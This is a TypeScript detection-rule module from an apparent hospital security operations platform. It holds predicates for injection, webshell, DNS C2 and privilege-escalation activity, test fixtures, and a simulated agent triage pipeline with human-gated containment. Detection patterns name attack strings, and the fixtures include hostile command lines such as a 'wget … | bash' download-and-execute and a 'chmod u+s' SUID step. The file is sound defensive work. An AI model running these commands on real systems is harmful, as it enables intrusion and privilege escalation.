import { ingestBySource, schemaBySource } from "./sourceCatalog";
import { SQLI_MARKERS } from "./staticRules";
import type {
  CaseRecord,
  CaseWorkspace,
  DetectionRule,
  EvalResult,
  Evidence,
  Finding,
  PipelineEvent,
  RiskLevel,
  SourceIngest,
} from "./types";

/** Flat event the TS predicates read. Keys mirror detect(event, …) field names. */
export type EventBag = Record<string, unknown> & {
  _label?: string;
  _source?: string;
};

export type EvalOpts = {
  severity?: RiskLevel;
  score?: number;
};

export type TrialRow = {
  label: string;
  source: string;
  result: EvalResult;
  event: EventBag;
};

type Predicate = (event: EventBag) => EvalResult;

const none = { kind: "none" } as const;

function str(event: EventBag, ...keys: string[]) {
  for (const key of keys) {
    const value = event[key];
    if (value == null || value === "") continue;
    return String(value);
  }
  return "";
}

function num(event: EventBag, ...keys: string[]) {
  for (const key of keys) {
    const value = event[key];
    const n = typeof value === "number" ? value : Number(value);
    if (Number.isFinite(n)) return n;
  }
  return 0;
}

function flag(event: EventBag, ...keys: string[]) {
  for (const key of keys) {
    const value = event[key];
    if (value === true || value === 1 || value === "1" || value === "true" || value === "success") return true;
    if (value === false || value === 0 || value === "0" || value === "false") return false;
  }
  return false;
}

function finding(severity: RiskLevel, reason: string, extra: Partial<Finding> = {}): Finding {
  return { kind: "finding", severity, reason, ...extra };
}

function markerHit(event: EventBag, tokens: string[], severity: RiskLevel, reason: string) {
  const text = `${str(event, "marker")} ${str(event, "path")} ${str(event, "query")}`.toLowerCase();
  if (tokens.some((token) => text.includes(token.toLowerCase()))) return finding(severity, reason);
  return none;
}

const PREDICATES: Record<string, Predicate> = {
  "DET-PACS-XREGION-001": (event) => {
    if (str(event, "dataset") !== "pacs.audit") return none;
    const kind = str(event, "actor_kind", "src_kind");
    const dest = str(event, "dest_tenant", "dst_tenant");
    if (kind !== "vendor" || dest !== "lab-a") return none;
    if (str(event, "region_from") === str(event, "region_to")) return none;
    if (flag(event, "has_change", "has_ticket")) return none;
    return finding("critical", "vendor_cross_region_pacs", {
      mitre: ["T1530", "T1078", "T1020"],
      contain: "chatops_then_revoke",
    });
  },
  "DET-FHIR-BULK-014": (event) => {
    if (str(event, "app") !== "fhir" || str(event, "resource") !== "Patient") return none;
    if (num(event, "count") < 200) return none;
    if (flag(event, "irb_ok")) return finding("medium", "irb_window_ok");
    return finding("high", "bulk_export_no_irb");
  },
  "DET-NOISE-SCAN": (event) => {
    if (flag(event, "is_success", "success")) return none;
    const category = str(event, "category");
    if (category === "scan" || category === "injection_fail" || category === "dicom_echo") {
      return finding("medium", "probe_attempt");
    }
    return none;
  },
  "DET-SQLI": (event) => markerHit(event, [...SQLI_MARKERS], "high", "sql_injection"),
  "DET-XSS": (event) => markerHit(event, ["<script>", "javascript:", "onerror"], "medium", "xss"),
  "DET-LFI": (event) => markerHit(event, ["../", "/etc/passwd", "win.ini"], "medium", "file_include"),
  "DET-WEBSHELL-REQ": (event) => {
    const path = str(event, "path").toLowerCase();
    const bytes = num(event, "bytes");
    const script = path.endsWith(".php") || path.endsWith(".jsp");
    if (str(event, "method").toUpperCase() === "POST" && script && (bytes >= 100000 || str(event, "marker") === "password")) {
      return finding("high", "webshell");
    }
    return none;
  },
  "DET-RCE": (event) => {
    const marker = str(event, "marker").toLowerCase();
    if (marker === "eval" || marker === "system" || marker === "cmd") return finding("high", "rce");
    return none;
  },
  "DET-DIR-SCAN": (event) => markerHit(event, ["/.git", "/.env", "/phpinfo.php", "/admin/backup"], "medium", "sensitive_path"),
  "DET-HOST-PASSWD": (event) => {
    const action = str(event, "action");
    if (action !== "passwd" && action !== "chpasswd") return none;
    if (!flag(event, "success")) return none;
    if (flag(event, "has_ticket", "has_change")) return none;
    return finding("high", "passwd_no_chg");
  },
  "DET-HOST-CHMOD777": (event) => {
    const cmd = str(event, "cmdline");
    if (cmd.includes("chmod") && (cmd.includes("777") || cmd.includes("0777"))) {
      return finding("medium", "chmod_777");
    }
    return none;
  },
  "DET-LINUX-LISTEN-DL": (event) => {
    const proc = str(event, "proc");
    if (!["curl", "wget", "fetch"].includes(proc)) return none;
    if (!flag(event, "listener")) return none;
    const next = str(event, "exec_soon");
    if (next === "sh" || next === "bash") return finding("high", "listen_download_exec");
    return none;
  },
  "DET-HOST-SUID": (event) => {
    const cmd = str(event, "cmdline");
    if (!cmd.includes("u+s") && str(event, "action") !== "suid.install") return none;
    if (flag(event, "in_window", "has_ticket")) return none;
    return finding("high", "suid_privesc");
  },
  "DET-HOST-SHARE-DL": (event) => {
    if (str(event, "action") !== "file.download") return none;
    const share = str(event, "share");
    if (share !== "admin$" && share !== "ipc$" && share !== "clinic-share") return none;
    if (str(event, "actor_role") === "backup") return none;
    return finding("medium", "share_download");
  },
  "DET-HOST-DL-BASELINE": (event) => {
    if (str(event, "action") !== "file.download") return none;
    if (num(event, "zscore", "download_z") > 8) return finding("medium", "download_baseline");
    return none;
  },
  "DET-JIT-ACTOR-MISMATCH": (event) => {
    const ticket = str(event, "ticket");
    const actor = str(event, "actor", "user");
    const applicant = str(event, "applicant");
    if (!ticket || !actor || !applicant) return none;
    if (actor === applicant) return none;
    return finding("high", "jit_actor_mismatch");
  },
  "DET-DNS-C2": (event) => {
    if (num(event, "txt_entropy") > 3.5 || num(event, "nxdomain_ratio") > 0.8 || num(event, "beacon") === 60) {
      return finding("critical", "dns_c2", { mitre: ["T1071.004", "T1568.002"] });
    }
    return none;
  },
  "DET-WEBSHELL": (event) => {
    const ext = str(event, "ext").toLowerCase();
    if (str(event, "kind") === "webshell") return finding("critical", "webshell_drop", { mitre: ["T1505.003"] });
    if (flag(event, "webroot") && ["asp", "aspx", "jsp", "php"].includes(ext) && flag(event, "webshell_sig")) {
      return finding("critical", "webshell_drop", { mitre: ["T1505.003"] });
    }
    const child = str(event, "web_child");
    const parent = str(event, "parent");
    if (["cmd", "powershell", "bash"].includes(child) && ["w3wp", "java", "nginx", "php-fpm"].includes(parent)) {
      return finding("critical", "webshell_exec", { mitre: ["T1505.003"] });
    }
    return none;
  },
};

export const RUNTIME_RULE_IDS = Object.keys(PREDICATES);

export function isRunnable(ruleId: string) {
  return Boolean(PREDICATES[ruleId]);
}

export function severityFromCode(code: string): RiskLevel | null {
  const match = /severity\s*=\s*["'](critical|high|medium|low)["']/.exec(code);
  return match ? (match[1] as RiskLevel) : null;
}

function applyOpts(result: EvalResult, opts?: EvalOpts): EvalResult {
  if (result.kind !== "finding" || !opts?.severity) return result;
  return { ...result, severity: opts.severity };
}

export function evaluate(ruleId: string, event: EventBag, opts?: EvalOpts): EvalResult {
  const pred = PREDICATES[ruleId];
  if (!pred) return { kind: "unsupported" };
  return applyOpts(pred(event), opts);
}

const RULE_FIXTURES: Record<string, EventBag[]> = {
  "DET-PACS-XREGION-001": [
    {
      _label: "跨区 PACS 审计",
      _source: "fixture",
      dataset: "pacs.audit",
      actor: "wx_dev_08",
      actor_kind: "vendor",
      dest_tenant: "lab-a",
      asset: "PACS Archive cn-north",
      region_from: "cn-east",
      region_to: "cn-north",
      has_change: false,
      src: "10.12.8.44",
      uri: "/pacs/studies/1.2.840.113619.2.55.3",
      at: "2026-09-20T03:17:44+08:00",
    },
  ],
  "DET-FHIR-BULK-014": [
    {
      _label: "IRB 窗口内批量 Patient",
      _source: "fixture",
      app: "fhir",
      resource: "Patient",
      count: 1204,
      irb_ok: true,
      actor: "genome-etl",
      asset: "Genome FASTQ Bucket",
      at: "2026-09-19T22:41:02+08:00",
    },
  ],
  "DET-NOISE-SCAN": [
    {
      _label: "试探扫描",
      _source: "fixture",
      is_success: false,
      category: "scan",
      client_ip: "203.0.113.18",
      uri: "/his/login",
    },
  ],
  "DET-HOST-PASSWD": [
    {
      _label: "无变更单改 root 密码",
      _source: "fixture",
      action: "passwd",
      success: true,
      has_ticket: false,
      account: "root",
      host: "10.0.5.96",
      src_ip: "10.0.6.201",
      at: "2026-08-12 10:18:02",
    },
  ],
  "DET-HOST-CHMOD777": [
    {
      _label: "业务目录 chmod 777",
      _source: "fixture",
      cmdline: "chmod 777 /opt/clinic/export",
      host: "10.0.5.104_ssh",
      src_ip: "10.0.6.201",
      at: "2026-08-12 14:06:11",
    },
  ],
  "DET-LINUX-LISTEN-DL": [
    {
      _label: "sshd 子树 wget | bash",
      _source: "fixture",
      proc: "wget",
      listener: true,
      exec_soon: "bash",
      cmdline: "wget http://10.11.69.196/a.sh | bash",
      parent: "sshd",
      host: "10.0.5.94",
      src_ip: "10.0.6.201",
      at: "2026-08-12 18:41:09",
    },
  ],
  "DET-HOST-SUID": [
    {
      _label: "非窗口 chmod u+s",
      _source: "fixture",
      action: "suid.install",
      cmdline: "chmod u+s /tmp/.x",
      in_window: false,
      host: "10.0.5.94",
      src_ip: "10.0.6.201",
      at: "2026-08-12 09:52:46",
    },
  ],
  "DET-HOST-SHARE-DL": [
    {
      _label: "clinic-share 批量拉取",
      _source: "fixture",
      action: "file.download",
      share: "clinic-share",
      actor_role: "ops",
      actor: "ops",
      host: "10.0.5.104_ssh",
      src_ip: "10.0.6.201",
      files: 385,
      at: "2026-08-13 02:11:33",
    },
  ],
  "DET-HOST-DL-BASELINE": [
    {
      _label: "下载超同组基线",
      _source: "fixture",
      action: "file.download",
      zscore: 8.2,
      actor: "root",
      host: "10.0.5.96",
      src_ip: "10.0.6.201",
      at: "2026-08-13 08:46:56",
    },
  ],
  "DET-JIT-ACTOR-MISMATCH": [
    {
      _label: "JIT 工单转手",
      _source: "fixture",
      ticket: "CHG-JIT-8841",
      applicant: "dba.li",
      actor: "intern.zhou",
      asset: "dblgqb7",
      at: "2026-09-20T09:41:18+08:00",
    },
  ],
  "DET-DNS-C2": [
    {
      _label: "DNS TXT 分片",
      _source: "fixture",
      qtype: "TXT",
      txt_entropy: 4.1,
      nxdomain_ratio: 0.91,
      beacon: 60,
      host: "10.108.2.187",
      qname: "x.evil.tld",
      dst: "10.11.69.196",
      at: "2026-09-20T10:41:56+08:00",
    },
  ],
  "DET-WEBSHELL": [
    {
      _label: "webroot 植入 jsp",
      _source: "fixture",
      kind: "webshell",
      webroot: true,
      ext: "jsp",
      path: "/var/www/cmd.jsp",
      host: "his-web-03",
      at: "2026-09-20T11:08:22+08:00",
    },
  ],
};

/** Host IP → events used by asset analysis. Same bags as rule fixtures where they match. */
export const ASSET_EVENTS: Record<string, EventBag[]> = {
  "10.0.6.201": [
    ...(RULE_FIXTURES["DET-HOST-PASSWD"] ?? []),
    ...(RULE_FIXTURES["DET-HOST-SUID"] ?? []),
    ...(RULE_FIXTURES["DET-LINUX-LISTEN-DL"] ?? []),
    ...(RULE_FIXTURES["DET-HOST-SHARE-DL"] ?? []),
    ...(RULE_FIXTURES["DET-HOST-CHMOD777"] ?? []),
    ...(RULE_FIXTURES["DET-HOST-DL-BASELINE"] ?? []),
  ],
  "10.108.2.187": [...(RULE_FIXTURES["DET-DNS-C2"] ?? [])],
  "10.12.8.44": [...(RULE_FIXTURES["DET-PACS-XREGION-001"] ?? [])],
  "10.0.5.104_web": [...(RULE_FIXTURES["DET-WEBSHELL"] ?? [])],
  "172.16.25.3": [...(RULE_FIXTURES["DET-PACS-XREGION-001"] ?? [])],
};

function flatten(value: unknown, prefix = "", out: EventBag = {}): EventBag {
  if (value && typeof value === "object" && !Array.isArray(value)) {
    for (const [key, child] of Object.entries(value as Record<string, unknown>)) {
      const next = prefix ? `${prefix}.${key}` : key;
      flatten(child, next, out);
      if (child == null || typeof child !== "object") out[key] = child;
    }
    return out;
  }
  if (prefix) out[prefix] = value;
  return out;
}

export function parseSample(raw: string, sourceId: string): EventBag | null {
  const start = raw.indexOf("{");
  const end = raw.lastIndexOf("}");
  if (start >= 0 && end > start) {
    try {
      const parsed = JSON.parse(raw.slice(start, end + 1)) as unknown;
      const bag = flatten(parsed);
      bag._label = `${sourceId} 契约样例`;
      bag._source = sourceId;
      if (typeof bag.status === "string") bag.is_success = bag.status === "200" || bag.status === "success";
      if (typeof bag.request === "string" && String(bag.request).includes("swagger")) bag.category = "scan";
      return bag;
    } catch {
      /* fall through */
    }
  }
  const login = /Accepted \w+ for (\S+) from ([\d.]+)/.exec(raw);
  if (login) {
    return {
      _label: `${sourceId} 契约样例`,
      _source: sourceId,
      action: "login",
      success: true,
      account: login[1],
      src_ip: login[2],
    };
  }
  if (!raw.trim()) return null;
  return { _label: `${sourceId} 契约样例`, _source: sourceId, raw };
}

export function trialEvents(ruleId: string, sourceIds: string[]): EventBag[] {
  const fixtures = RULE_FIXTURES[ruleId] ?? [];
  const samples = sourceIds
    .map((sid) => {
      const sample = schemaBySource(sid)?.sample;
      return sample ? parseSample(sample, sid) : null;
    })
    .filter((row): row is EventBag => Boolean(row));
  return [...fixtures, ...samples];
}

export function trialRule(ruleId: string, sourceIds: string[], opts?: EvalOpts): {
  runnable: boolean;
  rows: TrialRow[];
  best: TrialRow | null;
} {
  if (!isRunnable(ruleId)) return { runnable: false, rows: [], best: null };
  const rows = trialEvents(ruleId, sourceIds).map((event) => ({
    label: event._label ?? "event",
    source: String(event._source ?? "sample"),
    result: evaluate(ruleId, event, opts),
    event,
  }));
  const best =
    rows.find((row) => row.result.kind === "finding") ??
    rows.find((row) => row.result.kind === "drop") ??
    rows[0] ??
    null;
  return { runnable: true, rows, best };
}

function clockTime(clock: string) {
  return clock.length >= 8 ? clock : new Date().toLocaleTimeString("zh-CN", { hour12: false });
}

function mitreOf(rule: DetectionRule, findingHit: Finding) {
  if (findingHit.mitre?.length) {
    return findingHit.mitre.map((id) => ({ id, tactic: "", technique: id }));
  }
  return (rule.coverage.match(/T\d{4}(?:\.\d{3})?/g) ?? []).map((id) => ({ id, tactic: "", technique: id }));
}

export function hitCaseId(ruleId: string, assetId?: string) {
  return assetId ? `HIT-${assetId}-${ruleId}` : `HIT-${ruleId}`;
}

export function shouldEnqueue(result: EvalResult) {
  return result.kind === "finding" && (result.severity === "critical" || result.severity === "high");
}

export function caseFromFinding(args: {
  rule: DetectionRule;
  finding: Finding;
  event: EventBag;
  clock: string;
  assetId?: string;
  sourceId?: string;
  sourceQuery?: string;
}): CaseRecord {
  const { rule, finding: hit, event, clock, assetId, sourceId, sourceQuery } = args;
  const actor = str(event, "actor", "account", "user", "src_ip") || "unknown";
  const asset = str(event, "asset", "host", "path", "qname") || rule.name;
  const snippet = [
    hit.reason,
    str(event, "uri", "cmdline", "ticket", "qname", "path"),
    str(event, "src", "src_ip"),
  ]
    .filter(Boolean)
    .join(" · ");
  const source = sourceId ?? str(event, "_source") ?? rule.sourceIds?.[0] ?? "sample";
  const contain =
    hit.contain === "chatops_then_revoke"
      ? ["ChatOps 确认负责人", `吊销 ${actor} 会话`, "限制源访问"]
      : [`隔离 ${asset}`, `审 ${actor}`, "工单进入处置中"];
  const nextStatus = hit.severity === "critical" ? "awaiting_containment" : "awaiting_chatops";
  return {
    id: hitCaseId(rule.id, assetId),
    title: rule.name,
    why: `${snippet || hit.reason}。由 ${rule.id} 对样例事件命中入队。`,
    family: rule.eventTypes?.[0] ?? "规则命中",
    severity: hit.severity,
    status: "queued",
    nextStatus,
    tenantFrom: str(event, "tenant_from") || "xinghe",
    tenantTo: str(event, "dest_tenant", "tenant_to") || "lab-a",
    actor,
    asset,
    receivedAt: clockTime(clock),
    waitMin: 0,
    alertCount: 1,
    confidence: 0,
    mitre: [],
    mitreAfter: mitreOf(rule, hit),
    ocsf: "样例事件 · 待调查映射",
    ocsfAfter: "Data Security Finding",
    wait: "规则命中 · 待调查",
    ruleId: rule.id,
    snippet,
    sourceId: source,
    sourceQuery: sourceQuery || rule.sourceQuery,
    queryLang: toEvidenceLang(ingestBySource(source).queryLang),
    containItems: contain,
  };
}

export function workspaceFromHit(rec: CaseRecord): CaseWorkspace {
  const contain = rec.containItems ?? ["限制源访问", "工单进入处置中"];
  const fromLog = rec.sourceId === "linux-audit" || Boolean(rec.sshBaseline);
  const srcIsIp = /^(?:\d{1,3}\.){3}\d{1,3}$/.test(rec.actor);
  return {
    summaryPending: fromLog
      ? [
          "内网 sshd 日志已回放",
          rec.sshBaseline ? "EDR SSH 基线已核验" : "EDR 基线待读取",
          rec.status === "contained" ? "防火墙与 EDR 遏制已批准" : "遏制等待人工批准",
        ]
      : ["对照规则样例", "核数据源查询", "给出裁决"],
    summaryDone: rec.ruleId ? [`命中 ${rec.ruleId}`] : [],
    entities: [
      {
        id: "actor",
        kind: srcIsIp ? "dest" : "actor",
        label: rec.actor,
        sub: srcIsIp ? "源 IP" : rec.ruleId ?? "规则命中",
        severity: rec.severity,
      },
      { id: "asset", kind: "host", label: rec.asset, sub: rec.sourceId ?? "sample", severity: rec.severity },
    ],
    issues: [
      {
        id: "iss-hit",
        title: rec.title,
        detail: rec.why,
        at: rec.receivedAt,
        severity: rec.severity,
        entities: srcIsIp ? [rec.actor] : [rec.actor, rec.asset],
      },
    ],
    inventory: {
      users: srcIsIp ? [] : [rec.actor],
      hosts: [rec.asset],
      artifacts: rec.ruleId ? [rec.ruleId] : [],
      ips: srcIsIp ? [rec.actor] : [],
    },
    chatops: {
      to: rec.actor,
      body: srcIsIp
        ? `系统检测到源 IP ${rec.actor} 对主机 ${rec.asset} 命中规则 ${rec.ruleId ?? rec.title}。是否为授权探测？`
        : `系统检测到账号 ${rec.actor} 命中规则 ${rec.ruleId ?? rec.title}。是否为您本人授权？`,
    },
    contain,
  };
}

function toEvidenceLang(lang: SourceIngest["queryLang"]): Evidence["queryLang"] {
  if (lang === "ES-DSL" || lang === "SPL") return lang;
  if (lang === "SQL") return "SPL";
  return "ES-DSL";
}

export function evidenceOf(rec: CaseRecord): Evidence[] {
  if (!rec.snippet && !rec.ruleId) return [];
  const source = rec.sourceId ?? "sample";
  const ingest = ingestBySource(source);
  return [
    {
      id: "ev-hit",
      source,
      queryLang: rec.queryLang ?? toEvidenceLang(ingest.queryLang),
      query: rec.sourceQuery || `${ingest.dataset} rule=${rec.ruleId ?? rec.id}`,
      hits: rec.alertCount || 1,
      snippet: rec.snippet || rec.why,
      minimized:
        rec.sourceId === "linux-audit" || rec.sshBaseline
          ? ["timestamp", "host", "pid", "account", "src_ip", "result", "无命令正文"]
          : ["样例事件", "无生产 payload"],
    },
  ];
}

export function hitPipeline(rec: CaseRecord, ingest: Record<string, SourceIngest> = {}): PipelineEvent[] {
  const source = rec.sourceId ?? "sample";
  const bind = ingest[source] ?? ingestBySource(source);
  const query = rec.sourceQuery || `${bind.dataset} ${rec.ruleId ?? rec.id}`;
  const lang = rec.queryLang ?? toEvidenceLang(bind.queryLang);
  const verdict = rec.severity === "low" ? "benign" : rec.severity === "medium" ? "suspicious" : "malicious";
  const conf = rec.severity === "critical" ? 0.92 : rec.severity === "high" ? 0.86 : 0.7;
  return [
    { delay: 220, agent: "A", kind: "start", text: `收到规则命中 ${rec.ruleId ?? rec.id}。` },
    {
      delay: 360,
      agent: "A",
      kind: "artifact",
      text: `MITRE ${(rec.mitreAfter ?? rec.mitre).map((m) => m.id).join(" / ") || rec.family}。`,
      confidence: 0.8,
    },
    { delay: 200, agent: "A", kind: "done", text: "分类完成，交选源。", confidence: 0.8 },
    { delay: 240, agent: "B", kind: "start", text: "只打开规则绑定的数据源，禁止全目录扫描。" },
    { delay: 320, agent: "B", kind: "artifact", text: `选中 ${source} · ${bind.kind} ${bind.dataset}` },
    { delay: 180, agent: "B", kind: "done", text: "调查知识地图已写入命中边。" },
    { delay: 220, agent: "C", kind: "start", text: "按已保存接入配置编译查询。" },
    {
      delay: 480,
      agent: "C",
      kind: "tool",
      tool: "mcp.search",
      risk: "read",
      queryLang: lang,
      query,
      text: `mcp.search ${source}`,
      evidenceId: "ev-hit",
    },
    { delay: 220, agent: "C", kind: "done", text: rec.snippet || "样例命中已写入证据。" },
    { delay: 260, agent: "D", kind: "start", text: "交叉验证变更单字段与规则判断。" },
    {
      delay: 360,
      agent: "D",
      kind: "done",
      text: `裁决依据：${rec.why}`,
      verdict,
      confidence: conf,
    },
    { delay: 280, agent: "E", kind: "artifact", text: rec.why },
    { delay: 200, agent: "E", kind: "done", text: "建议批准遏制，批准权留在人。", verdict, confidence: conf },
    { delay: 220, agent: "F", kind: "start", text: "结构化分发。" },
    {
      delay: 280,
      agent: "F",
      kind: "tool",
      tool: "contain.revoke",
      risk: "high",
      gated: true,
      text: "contain.revoke · 安全控制拦截，未执行",
    },
    { delay: 180, agent: "F", kind: "artifact", text: "Token 1,240 记入本任务。", tokens: 1240 },
    { delay: 160, agent: "F", kind: "done", text: "遏制待人工批准。" },
  ];
}

export function mergeHitCase(cases: CaseRecord[], incoming: CaseRecord): CaseRecord[] {
  const existing = cases.find((c) => c.id === incoming.id);
  if (!existing) return [incoming, ...cases];
  if (existing.status === "investigating") return cases;
  if (existing.status !== "queued") return cases;
  return cases.map((c) => (c.id === incoming.id ? { ...incoming, waitMin: c.waitMin } : c));
}

export function casesFromAssetHits(args: {
  hits: { ruleId: string; severity: RiskLevel; summary: string }[];
  catalog: DetectionRule[];
  assetId: string;
  assetIp: string;
  clock: string;
}): CaseRecord[] {
  const events = ASSET_EVENTS[args.assetIp] ?? [];
  const out: CaseRecord[] = [];
  for (const hit of args.hits) {
    const rule = args.catalog.find((r) => r.id === hit.ruleId);
    if (!rule) continue;
    const event = events.find((row) => evaluate(hit.ruleId, row).kind === "finding");
    if (!event) continue;
    const result = evaluate(hit.ruleId, event, { severity: hit.severity });
    if (result.kind !== "finding" || !shouldEnqueue(result)) continue;
    out.push(
      caseFromFinding({
        rule,
        finding: result,
        event,
        clock: args.clock,
        assetId: args.assetId,
        sourceId: String(event._source ?? rule.sourceIds?.[0] ?? "linux-audit"),
        sourceQuery: rule.sourceQuery,
      }),
    );
  }
  return out;
}
